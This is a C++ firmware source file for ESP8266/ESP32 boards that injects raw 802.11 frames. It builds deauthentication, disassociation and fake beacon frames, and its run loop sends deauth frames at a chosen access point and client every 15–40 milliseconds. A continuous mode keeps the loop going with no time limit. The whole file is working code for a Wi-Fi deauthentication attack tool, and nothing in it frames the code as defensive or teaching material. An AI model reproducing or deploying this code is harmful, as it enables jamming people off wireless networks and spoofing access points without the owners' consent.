// src/injector.cpp  — raw 802.11 injection + continuous run loop
#include "injector.h"
#include "capabilities.h"
#include <string.h>
#include <Arduino.h>

#if defined(ESP8266)
  #include <ESP8266WiFi.h>
  extern "C" {
    #include <user_interface.h>
  }
#elif defined(ESP32)
  #include <WiFi.h>
  #include <esp_wifi.h>
#endif

namespace inject {

static bool send_raw(const uint8_t* frame, size_t len) {
#if defined(ESP8266)
  return wifi_send_pkt_freedom((uint8_t*)frame, len, 0) == 0;
#elif defined(ESP32)
  return esp_wifi_80211_tx(WIFI_IF_STA, frame, len, true) == ESP_OK;
#endif
}

static uint32_t g_next_send = 0;
static uint8_t  g_channel   = 1;

void set_channel(uint8_t ch) {
  if (!cap::channel_supported(ch)) return;
  g_channel = ch;
#if defined(ESP8266)
  wifi_set_channel(ch);
#elif defined(ESP32)
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
#endif
}

size_t emit(proto::InjectKind kind,
            const uint8_t bssid[6], const uint8_t sta[6],
            const char* ssid, uint8_t channel) {
  uint8_t frame[128];
  size_t len = 0;
  switch (kind) {
    case proto::InjectKind::DEAUTH:
      len = proto::build_deauth(frame, sizeof(frame), bssid, sta, 7);
      break;
    case proto::InjectKind::DISASSOC:
      len = proto::build_disassoc(frame, sizeof(frame), bssid, sta, 8);
      break;
    case proto::InjectKind::BEACON: {
      const uint8_t* s = reinterpret_cast<const uint8_t*>(ssid ? ssid : "");
      len = proto::build_beacon(frame, sizeof(frame), bssid, s,
                                (uint8_t)strlen(reinterpret_cast<const char*>(s)),
                                channel);
      break;
    }
    default:
      return 0;
  }
  if (len == 0) return 0;
  return send_raw(frame, len) ? len : 0;
}

size_t tick(sm::Machine& m, const cfg::Config& c) {
  auto& ctx = m.ctx();
  if (ctx.state != sm::State::RUNNING) return 0;
  uint32_t now = millis();
  if (!ctx.continuous && now >= ctx.deadline_ms) return 0;
  if (now < g_next_send) return 0;

  size_t n = emit(proto::InjectKind::DEAUTH, ctx.target_bssid, ctx.target_sta,
                  nullptr, ctx.channel);
  ctx.frames_sent += (n ? 1 : 0);
  g_next_send = now + (cfg::has(c, cfg::F_AUTO_RECONNECT) ? 15u : 40u);
  return n;
}

} // namespace inject
